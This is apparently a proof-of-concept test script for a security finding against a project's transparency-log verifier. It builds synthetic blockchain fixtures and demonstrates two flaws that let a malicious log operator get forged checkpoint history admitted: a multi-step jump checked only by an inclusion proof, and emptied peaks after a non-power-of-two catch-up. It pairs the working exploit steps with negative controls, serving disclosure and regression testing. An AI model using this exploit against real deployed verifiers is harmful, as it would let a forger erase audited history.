#!/usr/bin/env python3
"""
PoC B-01 [BLOCKER]: 0x14 Stateful Multi-Step Jump History Erasure (seq=3 -> seq=5)
and Non-Power-of-2 checkpoints_peaks=[] Wipe (seq=1 -> seq=4 -> seq=5, 99.7% of seq values).

Root causes in tools/seallink_verifier.py:
  1. Multi-step catch-up (lines 10173-10190) validates ONLY a single-leaf RFC 9162
     head_inclusion_proof for ex_head (e.g. seq=3 -> leaf_index=2) inside cp_new.checkpoints_root,
     and NEVER verifies an RFC 9162 consistency proof against ex_head.checkpoints_root.
     A malicious log operator rewrites historical checkpoints cp_1 and cp_2 while retaining
     only leaf cp_3, gets ADMIT on seq=5, and locks the forged history root into FencedJournal!
  2. Any skip catch-up landing on a non-(2^k + 1) seq (e.g. seq=1 -> seq=4; 4,084 of 4,096
     checkpoint sequences = 99.7%) persists checkpoints_peaks = [] (lines 10384-10399).
     On the very next consecutive checkpoint (seq=4 -> seq=5), line 10277 skips
     checkpoints_root verification whenever ex_peaks is empty: a malicious operator sets
     cp_5.checkpoints_root to arbitrary bytes ("de"*32), erasing ALL history including cp_4
     itself, gets ADMIT, and locks ["de"*32] into checkpoints_peaks!

Includes explicit POSITIVE EXPLOIT ASSERTIONS and NEGATIVE CONTROLS under strict
Draft 2020-12 JSON Schema validation against unmodified commit e28f381.
"""
from __future__ import annotations

import copy
import hashlib
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def h32(label: str) -> str:
    return hashlib.sha256(f"b01:{label}".encode("utf-8")).hexdigest()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def kp(label: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"b01-k:{label}")
    cpk = sl.compressed_pubkey(sk)
    xpk = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk, _ = sl.compile_script_policy(owner_pol)
    return {
        "sk": sk,
        "cpk": cpk,
        "xpk": xpk,
        "owner_pol": owner_pol,
        "spk_hex": spk.hex(),
        "role_pol": {"m": 1, "pks": [xpk]},
    }


def make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blocks = {bh(h): h for h in range(tip_h - 500, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 500, tip_h + 1)}
    return {
        "network": "main",
        "genesis": GENESIS_MAIN,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_median_time_past": now - 300,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "clock_source": "operational_utc",
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blocks,
        "block_times": block_times,
        "names": {},
        "txs": {},
    }


def add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, dict[str, Any]],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "confirmed_height": h,
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "version": 2,
        "inputs": inputs or [],
        "outputs": outs,
    }
    if opreturn_hex is not None:
        tx["opreturn_hex"] = opreturn_hex
    ch["txs"][txid] = tx


def build_log_fixture() -> dict[str, Any]:
    ch = make_chain(tip_h=750000, now=1770000000)
    k_own = kp("notary-own")
    k_not = kp("notary-role")
    k_seal = kp("log-seal")

    iss_name = "id/notary-b01"
    iss_reg = {"txid": h32("notary-reg"), "vout": 0}
    nrec = sv.make_name_history(
        iss_name, iss_reg, k_own["owner_pol"], {"link": {"notary": k_not["xpk"]}}, first_height=749550, update_height=749560
    )
    for u in nrec["updates"]:
        uh = int(u["confirmed_height"])
        ubh = bh(uh)
        u["block_hash"] = ubh
        ch["blocks"][ubh] = uh
    ch["names"][iss_name] = nrec

    fund_tx = h32("fund-tx")
    gen_tx = h32("gen-seal-tx")
    add_tx(
        ch,
        fund_tx,
        749610,
        {"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 50000, "spent_by_txid": gen_tx}},
        inputs=[sv.make_segwit_input(h32("cb0"), 0, witness_extra=[k_seal["cpk"]], prevout_script_pubkey_hex=k_seal["spk_hex"])],
    )
    add_tx(
        ch,
        gen_tx,
        749620,
        {"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 10000}},
        inputs=[sv.make_segwit_input(fund_tx, 0, witness_extra=[k_seal["cpk"]], prevout_script_pubkey_hex=k_seal["spk_hex"])],
    )
    gen_op = {"txid": gen_tx, "vout": 0}
    log_id = sl.compute_log_id("main", GENESIS_MAIN, "notary", iss_name, iss_reg, gen_op)

    issuer_pin = {
        "name": iss_name,
        "owner_policy": k_own["owner_pol"],
        "registration": iss_reg,
        "role_policy": k_not["role_pol"],
    }

    def anchor_cp(
        ch_obj: dict[str, Any],
        *,
        seq: int,
        prev_op: dict[str, Any],
        prev_sid: str | None,
        cp_root: str,
        cum_entries: int,
        h: int,
        tx_tag: str,
    ) -> tuple[dict[str, Any], str, dict[str, Any], str]:
        payload: dict[str, Any] = {
            "batch_count": 1,
            "batch_root": h32(f"batch-{tx_tag}"),
            "checkpoints_root": cp_root,
            "cumulative_entries_count": cum_entries,
            "denials_root": sl.SMT_EMPTY_ROOT,
            "genesis": GENESIS_MAIN,
            "genesis_seal_outpoint": gen_op,
            "issuer": issuer_pin,
            "log_id": log_id,
            "network": "main",
            "next_log_policy": k_seal["owner_pol"],
            "next_log_vout": 1,
            "prev_log_outpoint": prev_op,
            "role": "notary",
            "seq": seq,
            "terminal": False,
            "type": "seallink-log-checkpoint/1",
        }
        if prev_sid is not None:
            payload["prev_checkpoint_id"] = prev_sid
        env = sl.sign_envelope(payload, [k_not["sk"]])
        assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", env, require_jsonschema=True) is None
        sid = sl.checkpoint_state_id(payload)
        txid = h32(f"cp-tx-{tx_tag}")
        ch_obj["txs"][prev_op["txid"]]["outputs"][str(prev_op["vout"])]["spent_by_txid"] = txid
        add_tx(
            ch_obj,
            txid,
            h,
            {"1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 9000}},
            inputs=[sv.make_segwit_input(prev_op["txid"], prev_op["vout"], witness_extra=[k_seal["cpk"]], prevout_script_pubkey_hex=k_seal["spk_hex"])],
            opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(env)).hex(),
        )
        return env, txid, {"txid": txid, "vout": 1}, sid

    return {
        "ch": ch,
        "gen_op": gen_op,
        "log_id": log_id,
        "anchor_cp": anchor_cp,
    }


def _root_for(leaves: list[bytes]) -> str:
    return sl.EMPTY_CHECKPOINTS_ROOT if not leaves else sl.rfc9162_mth(leaves).hex()


def test_part_a_multistep_history_erasure() -> None:
    """Part A: Jumping seq=3 -> seq=5 erases cp_1 and cp_2 while retaining only leaf cp_3."""
    fx = build_log_fixture()
    ch = fx["ch"]
    anchor_cp = fx["anchor_cp"]
    log_id = fx["log_id"]

    # Honest cp_1 -> cp_2 -> cp_3 (capture live head ChainView snapshot at each confirmation)
    cp1, tx1, op1, sid1 = anchor_cp(ch, seq=1, prev_op=fx["gen_op"], prev_sid=None, cp_root=_root_for([]), cum_entries=1, h=749630, tx_tag="a-1")
    ch_at_1 = copy.deepcopy(ch)
    l1 = sl.ckpt_leaf(1, sid1)
    cp2, tx2, op2, sid2 = anchor_cp(ch, seq=2, prev_op=op1, prev_sid=sid1, cp_root=_root_for([l1]), cum_entries=2, h=749640, tx_tag="a-2")
    ch_at_2 = copy.deepcopy(ch)
    l2 = sl.ckpt_leaf(2, sid2)
    cp3, tx3, op3, sid3 = anchor_cp(ch, seq=3, prev_op=op2, prev_sid=sid2, cp_root=_root_for([l1, l2]), cum_entries=3, h=749650, tx_tag="a-3")
    ch_at_3 = copy.deepcopy(ch)
    l3 = sl.ckpt_leaf(3, sid3)

    # Malicious cp_4' -> cp_5' ERASING historical leaves l1 & l2 while keeping l3!
    ch_atk = copy.deepcopy(ch)
    fake_l1 = sl.ckpt_leaf(1, h32("erased-cp1-history"))
    fake_l2 = sl.ckpt_leaf(2, h32("erased-cp2-history"))
    r4_bad = _root_for([fake_l1, fake_l2, l3])
    cp4_b, tx4_b, op4_b, sid4_b = anchor_cp(ch_atk, seq=4, prev_op=op3, prev_sid=sid3, cp_root=r4_bad, cum_entries=4, h=749660, tx_tag="a-4b")
    ch_atk_at_4 = copy.deepcopy(ch_atk)
    l4_b = sl.ckpt_leaf(4, sid4_b)
    bad_leaves_5 = [fake_l1, fake_l2, l3, l4_b]
    r5_bad = _root_for(bad_leaves_5)
    cp5_b, tx5_b, _, _ = anchor_cp(ch_atk, seq=5, prev_op=op4_b, prev_sid=sid4_b, cp_root=r5_bad, cum_entries=5, h=749670, tx_tag="a-5b")
    bad_proof_3_in_5 = sl.rfc9162_inclusion_proof(bad_leaves_5, 2)

    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )
    j_base = sv.FencedJournal(h32("j-b01-a"), write_token=1, chain_scope=("main", GENESIS_MAIN))
    for cp_i, tx_i, ch_i in ((cp1, tx1, ch_at_1), (cp2, tx2, ch_at_2), (cp3, tx3, ch_at_3)):
        r = v.verify_log_checkpoint(cp_i, tx_i, sv.ChainView(ch_i), journal=j_base)
        assert r.verdict == "ADMIT", f"honest seed failed: {r}"
    assert j_base.log_heads[log_id]["max_seq"] == 3

    # NEGATIVE CONTROL A: Advancing step-by-step 3 -> 4' on rewritten cp_1/cp_2 REFUSES LOG_COMPROMISED!
    j_neg = copy.deepcopy(j_base)
    r_neg = v.verify_log_checkpoint(cp4_b, tx4_b, sv.ChainView(ch_atk_at_4), journal=j_neg)
    assert r_neg.verdict == "REFUSE" and r_neg.refusal_code == "LOG_COMPROMISED", f"Neg control A failed: {r_neg}"
    print(f"[PART A — NEGATIVE CONTROL PASS] Step-by-step 3->4' with rewritten cp_1/cp_2 refused: {r_neg.refusal_code}")

    # POSITIVE EXPLOIT A: Skipping 3 -> 5' with head_inclusion_proof of ONLY leaf 3 -> ADMIT + locks forged root!
    j_pos = copy.deepcopy(j_base)
    r_pos = v.verify_log_checkpoint(
        cp5_b,
        tx5_b,
        sv.ChainView(ch_atk),
        journal=j_pos,
        head_inclusion_proof=bad_proof_3_in_5,
    )
    assert r_pos.verdict == "ADMIT", f"Expected exploit A ADMIT, got {r_pos}"
    assert j_pos.log_heads[log_id]["max_seq"] == 5
    assert j_pos.log_heads[log_id]["checkpoints_peaks"] == [r5_bad]
    assert sl.rfc9162_verify_inclusion(l1, 0, 4, bad_proof_3_in_5["hashes"], r5_bad) is False
    print(
        f"[PART A — POSITIVE EXPLOIT CONFIRMED] Multi-step jump seq=3->5' ADMITTED with erased cp_1/cp_2; "
        f"forged root {r5_bad[:16]}... locked into journal.checkpoints_peaks!"
    )


def test_part_b_non_power_of_2_peaks_wipe() -> None:
    """Part B: Honest skip catch-up seq=1 -> seq=4 wipes checkpoints_peaks=[], allowing arbitrary cp_5.checkpoints_root."""
    fx = build_log_fixture()
    ch = fx["ch"]
    anchor_cp = fx["anchor_cp"]
    log_id = fx["log_id"]

    # Honest chain cp_1 -> cp_2 -> cp_3 -> cp_4 (snapshot live head at each confirmation)
    cp1, tx1, op1, sid1 = anchor_cp(ch, seq=1, prev_op=fx["gen_op"], prev_sid=None, cp_root=_root_for([]), cum_entries=1, h=749630, tx_tag="b-1")
    ch_at_1 = copy.deepcopy(ch)
    l1 = sl.ckpt_leaf(1, sid1)
    cp2, tx2, op2, sid2 = anchor_cp(ch, seq=2, prev_op=op1, prev_sid=sid1, cp_root=_root_for([l1]), cum_entries=2, h=749640, tx_tag="b-2")
    ch_at_2 = copy.deepcopy(ch)
    l2 = sl.ckpt_leaf(2, sid2)
    cp3, tx3, op3, sid3 = anchor_cp(ch, seq=3, prev_op=op2, prev_sid=sid2, cp_root=_root_for([l1, l2]), cum_entries=3, h=749650, tx_tag="b-3")
    ch_at_3 = copy.deepcopy(ch)
    l3 = sl.ckpt_leaf(3, sid3)
    cp4, tx4, op4, sid4 = anchor_cp(ch, seq=4, prev_op=op3, prev_sid=sid3, cp_root=_root_for([l1, l2, l3]), cum_entries=4, h=749660, tx_tag="b-4")
    ch_at_4 = copy.deepcopy(ch)

    # Honest inclusion proof of leaf 1 (index 0) inside honest cp_4 (tree_size=3 -> seq=4 is NOT 2^k + 1!)
    hon_proof_1_in_4 = sl.rfc9162_inclusion_proof([l1, l2, l3], 0)

    # Malicious cp_5 replaces checkpoints_root with arbitrary "de"*32 (erasing ALL of cp_1..cp_4 including cp_4!)
    forged_root_5 = "de" * 32
    cp5_forged, tx5_forged, _, _ = anchor_cp(
        ch,
        seq=5,
        prev_op=op4,
        prev_sid=sid4,
        cp_root=forged_root_5,
        cum_entries=5,
        h=749670,
        tx_tag="b-5-forged",
    )

    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )

    # NEGATIVE CONTROL B: Step-by-step verifier (1->2->3->4) keeps intact peaks and REFUSES cp5_forged!
    j_neg = sv.FencedJournal(h32("j-b01-b-neg"), write_token=1, chain_scope=("main", GENESIS_MAIN))
    for cp_i, tx_i, ch_i in ((cp1, tx1, ch_at_1), (cp2, tx2, ch_at_2), (cp3, tx3, ch_at_3), (cp4, tx4, ch_at_4)):
        r = v.verify_log_checkpoint(cp_i, tx_i, sv.ChainView(ch_i), journal=j_neg)
        assert r.verdict == "ADMIT", f"Neg seed failed: {r}"
    assert len(j_neg.log_heads[log_id]["checkpoints_peaks"]) == 2
    r_neg = v.verify_log_checkpoint(cp5_forged, tx5_forged, sv.ChainView(ch), journal=j_neg)
    assert r_neg.verdict == "REFUSE" and r_neg.refusal_code == "LOG_COMPROMISED", f"Neg control B failed: {r_neg}"
    print(f"[PART B — NEGATIVE CONTROL PASS] Step-by-step verifier (intact peaks) refused forged cp_5: {r_neg.refusal_code}")

    # POSITIVE EXPLOIT B: Honest catch-up 1 -> 4 wipes checkpoints_peaks=[]; consecutive 4 -> 5 ADMITS "de"*32!
    j_pos = sv.FencedJournal(h32("j-b01-b-pos"), write_token=1, chain_scope=("main", GENESIS_MAIN))
    assert v.verify_log_checkpoint(cp1, tx1, sv.ChainView(ch_at_1), journal=j_pos).verdict == "ADMIT"
    r4_p = v.verify_log_checkpoint(cp4, tx4, sv.ChainView(ch_at_4), journal=j_pos, head_inclusion_proof=hon_proof_1_in_4)
    assert r4_p.verdict == "ADMIT", f"Honest 1->4 catch-up failed: {r4_p}"
    assert j_pos.log_heads[log_id]["checkpoints_peaks"] == [], j_pos.log_heads[log_id]

    r5_p = v.verify_log_checkpoint(cp5_forged, tx5_forged, sv.ChainView(ch), journal=j_pos)
    assert r5_p.verdict == "ADMIT", f"Expected exploit B ADMIT, got {r5_p}"
    assert j_pos.log_heads[log_id]["max_seq"] == 5
    assert j_pos.log_heads[log_id]["checkpoints_peaks"] == [forged_root_5]
    print(
        f"[PART B — POSITIVE EXPLOIT CONFIRMED] Honest skip 1->4 wiped checkpoints_peaks=[]; "
        f"consecutive 4->5 ADMITTED arbitrary checkpoints_root={forged_root_5[:16]}... and locked it into FencedJournal!"
    )


def main() -> None:
    assert sv.jsonschema_available(), "jsonschema MUST be installed"
    test_part_a_multistep_history_erasure()
    test_part_b_non_power_of_2_peaks_wipe()
    print("ALL B-01 ASSERTIONS PASSED")


if __name__ == "__main__":
    main()
